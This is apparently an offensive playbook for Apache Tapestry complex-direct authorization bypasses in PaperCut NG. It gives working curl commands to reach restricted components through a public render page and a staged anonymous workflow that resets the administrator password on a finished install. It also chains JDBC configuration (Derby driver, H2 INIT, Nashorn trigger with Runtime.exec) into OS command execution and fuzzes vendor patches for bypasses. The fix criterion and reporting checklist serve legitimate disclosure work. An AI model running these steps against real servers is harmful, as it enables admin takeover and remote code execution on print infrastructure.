# Apache Tapestry — Direct Service Component Field Playbook

## Complex-direct component authorization mismatch

**When to use:** Any Tapestry 3+ application where you can observe a legitimate direct-component request (a POST to `/app?service=direct/...`) and want to test whether the framework authorizes the *rendered* page or the *owning* page of the invoked component. Also the primary pivot for CVE-class authorization bugs in PaperCut NG/MF and any Tapestry app exposing admin/configuration components.

**Preconditions:** Valid session or a captured unauthenticated direct request; knowledge of at least one restricted component path and its owning page; the target does not filter the `service=direct/` query string.

**Core mechanism:** A *simple* direct request encodes the page to render and the component path on that same page. A *complex* direct request adds a separate segment naming the page that *owns* the component. The engine activates the render page, resolves the component from the owner page, then fires the component. Authorization is therefore required on both.

### Step 1 — Capture a legitimate baseline

1. Log in as a low-privilege or, ideally, admin user.
2. Trigger a component that renders a direct-component request (e.g. a quick-find form submit).
3. Record the full request line, method, body, hidden form state, and component path.
4. Store the raw request verbatim; every later test is a substitution against this baseline.

```http
POST /app?service=direct/ / / / HTTP/1.1
Host: target
```

### Step 2 — Build the complex-direct request shape

Request layout (Tapestry 3 `DirectService`):

```
/app?service=direct/<context>/<renderPage>/<ownerPage>/<componentPath>
```

1. Keep the owner page and component path **constant** (the restricted pair).
2. Substitute the render page with every page reachable without a session: error, exception, login, landing, home, blank/default.
3. Keep method, body, cookies, and hidden state identical to the baseline.
4. Send each variant.

```bash
for p in Error Exception Login Home default; do
  curl -sk -X POST "https://target/app?service=direct/1/$p/ConfigEditor/quickFindForm" \
    -b cookies.txt --data-binary @baseline_body.txt -o "resp_$p.txt" -w "%{http_code} $p\n"
done
```

### Step 3 — Judge on side effects, not status codes

1. Compare full response bodies between variants (length, redirect target, body markers) — not just HTTP status.
2. **Never** conclude "not triggered" from an error page. The component may have executed and then the render page failed.
3. Establish server-side effect: database/config writes, spawned processes, log entries, new files, audit rows, session creation.
4. Treat "public page renders 200 while a privileged component's side effect occurs" as confirmed object-level authorization bypass.

### Step 4 — Place the finding correctly

Record it as **authorization mismatch / object-level authorization bypass**, not login bypass. The request may be fully anonymous, render a public page successfully, and still execute a component owned by an administrative page.

---

## PaperCut NG — re-opening the completed-setup workflow via complex direct

**When to use:** PaperCut NG **26.0.4-PO build 76508** (fixed in build **76530**) and only while `system.setup-completed` is true and setup should be closed. This is a distinct failure mode from simply reaching `ConfigEditor`: it re-enables the post-install administrator setup workflow.

**Preconditions:** PaperCut NG 26.0.4-PO build 76508 specifically. Completed installation (`system.setup-completed = true`). Anonymous access to the app context. Setup pages present but guarded by `BaseSetupPage.pageValidate`.

**Mechanism:** A simple direct request for a setup page hits `BaseSetupPage.pageValidate`, which redirects to `Home` because setup is complete. A complex-direct request makes public `Home` the render page and puts the setup form on the *component* page. Tapestry validates `Home` and never calls the setup page's `pageValidate`, so the completed-setup gate never executes.

### Step 1 — Confirm setup is already complete

1. Note the current admin credentials and the org/user-source configuration before touching anything.
2. Attempt a *simple* direct request to a setup component; expect a redirect to `Home`.

```bash
curl -sk -o /dev/null -w "%{http_code} %{redirect_url}\n" \
  "https://target/app?service=direct/SetupAdmin/$Form"
```

### Step 2 — Escalate to complex-direct against the setup page

```bash
curl -sk -X POST "https://target/app?service=direct/1/Home/SetupAdmin/\$Form" \
  -c cookies.txt -o setupadmin.html -w "%{http_code}\n"
```

1. Repeat the `direct/1/<publicPage>/<ownerPage>/<component>` shape with every unauthenticated render page (`Home`, `Error`, `Exception`, login page, landing page).
2. Expect the setup form to render where a simple request was redirected away.

### Step 3 — Run the full setup workflow in order

A single `SetupAdmin` request is **not** the exploit. The workflow must be driven stage by stage, retaining each stage's normal form fields and state:

| Order | Request | Effect |
|---|---|---|
| 1 | `POST /app?service=direct/1/Home/SetupAdmin/$Form` | Changes the administrator password |
| 2 | `POST /app?service=direct/1/Home/SetupOrgType/$Form` | Sets organization type |
| 3 | `POST /app?service=direct/1/Home/SetupUserSource/$Form` | Selects a user source (reported test chose *no synchronization*) |
| 4 | `POST /app?service=direct/1/Home/SetupVerify/$Form` | Confirms setup |

```bash
curl -sk -X POST "https://target/app?service=direct/1/Home/SetupOrgType/\$Form"   -b cookies.txt --data-binary @stage2.txt -o s2.html
curl -sk -X POST "https://target/app?service=direct/1/Home/SetupUserSource/\$Form" -b cookies.txt --data-binary @stage3.txt -o s3.html
curl -sk -X POST "https://target/app?service=direct/1/Home/SetupVerify/\$Form"     -b cookies.txt --data-binary @stage4.txt -o s4.html
```

1. Parse each response for the hidden state/next-form fields and feed them into the next stage.
2. In the user-source stage, choose the *no synchronization* option as in the reported test.
3. Verify the new admin password by authenticating fresh.

### Step 4 — Chain to command execution (optional)

1. Authenticate with the password set in stage 1.
2. Check for the separate Scan-to-Fax executable-selection flaw; if its prerequisites are met, it yields command execution.
3. Do not stop at admin access when a reachable code-execution path exists — document the chain end-to-end.

---

## Turning exposed configuration components into server-side execution

**When to use:** You have reached a privileged configuration component (e.g. PaperCut's external identity lookup) that exposes database-driver configuration to a lower-privileged or anonymous actor. Goal: prove a complete server-side SQL execution primitive and escalate to OS command execution.

**Preconditions:** Write access to the configuration component; the JDBC driver classes must be loadable by the app server; a workflow step that actually *opens* the connection or *evaluates* the query.

### Step 1 — Enumerate the exposed controls

Audit for a complete driver-execution primitive. All five must be attacker-controlled:

| Control | Purpose |
|---|---|
| Driver class | Which JDBC engine handles the URL |
| JDBC URL | Connection target |
| Query text | Statement to run |
| Enable/disable state | Whether the config is live |
| Triggering workflow | The action that consumes the config (e.g. a user/card search) |

1. Confirm each field is settable through the reachable component.
2. Confirm the trigger: invoke the user/card search and observe that the *modified* configuration is consumed (connection opened against your URL / your query executed).

### Step 2 — Enumerate every JDBC driver on the classpath

Do not assume one engine. Build the list:

```bash
# inspect the deployed app / server lib dirs
find / -iname '*derby*.jar' -o -iname '*h2*.jar' -o -iname '*hsqldb*.jar' -o -iname '*sqlite*j*.jar' 2>/dev/null
```

1. For each driver, enumerate its bridging features: `INIT` scripts, `CREATE ALIAS`, stored procedures, triggers, scripting engines (Nashorn/GraalJS), `CREATE LINKED TABLE`, class loading.
2. Test whether driver A can open a URL belonging to driver B and reach B's initialization features.

### Step 3 — Reported chain: Derby driver → H2 URL → INIT → Nashorn trigger

1. Set driver class to the bundled **Derby** driver.
2. Set JDBC URL to an **H2** URL so Derby opens H2.
3. In the H2 `INIT` inline statement, create a JavaScript-backed trigger.
4. Because Nashorn is present, the script reaches Java APIs and starts an OS process.

```sql
CREATE TRIGGER t BEFORE INSERT ON your_table CALL "javascript:java.lang.Runtime.getRuntime().exec('id')"
```

(Exact INIT syntax and alias/procedure primitives vary by H2 version — verify against the target's H2 build and the H2 `INIT`/alias documentation before use.)

5. Trigger the search that evaluates the connection, and confirm execution via an out-of-band channel (outbound request, written file, spawned process).

### Step 3b — Generalization

Report the *audit rule*, not just the chain: enumerate every JDBC driver already on the classpath, then for each pair test whether one engine's connection can reach another engine's initialization, alias, procedure, trigger, scripting, or class-loading features.

---

## Patch-bypass testing on fixes

**When to use:** After the vendor ships a fix for any complex-direct authorization bug. Also as a pre-patch check of your own denylist logic.

**Preconditions:** A known restricted component path plus its owner page; a list of unauthenticated render pages; access to equivalent route encodings.

### Step 1 — Do not test only the original public page

1. Re-run the exact restricted-component request against **every** unauthenticated render page: `Error`, `Exception`, `Home`, login, landing, default, and any additional public page discovered.
2. Keep the owner page and component path constant across all variants.

```bash
for p in Error Exception Home Login default ""; do
  curl -sk -X POST "https://target/app?service=direct/1/$p/ConfigEditor/quickFindForm" \
    -b cookies.txt --data-binary @baseline_body.txt -o "chk_$p.html" -w "%{http_code} $p\n"
done
```

### Step 2 — Vary route encoding

1. Repeat with equivalent encodings of the same path: case variations, `%2F` vs `/`, double slashes, trailing separators, dot segments, alternative separators accepted by the servlet container.
2. Also vary the context segment value — it is not inherently security-sensitive and historically accepted values other than `1`.

```bash
for c in 0 1 2 abc ""; do
  curl -sk -X POST "https://target/app?service=direct/$c/Home/ConfigEditor/quickFindForm" \
    -b cookies.txt --data-binary @baseline_body.txt -o "ctx_$c.html" -w "%{http_code} ctx=$c\n"
done
```

### Step 3 — Pass/fail criteria

| Result | Verdict |
|---|---|
| Component triggered from any unauthenticated render page | Fix is a denylist → bypassable, still vulnerable |
| Denylist blocks `Error`/`Exception` but `Home` reaches the component | Fix incomplete |
| Both render-page and owner-page authorization enforced | Fix is durable |

**Durable fix criterion (report this):** authorization must be applied to the component action **and** its owning page, independently of whichever page was selected for rendering.

---

## Reporting checklist

| Item | Fill in |
|---|---|
| Product / version / build | e.g. PaperCut NG 26.0.4-PO build 76508 |
| Tapestry version | 3.x confirmed via `service=direct/` handling |
| Component path + owner page | verbatim |
| Render page(s) reached | list all tested |
| Setup-completed state | true/false, and which request form triggered |
| Observed server-side effect | DB write, process start, config change, auth change |
| Patch state | fixed / denylist-only / vulnerable |
| Prerequisite chain | setup-workflow → admin → RCE, if applicable |
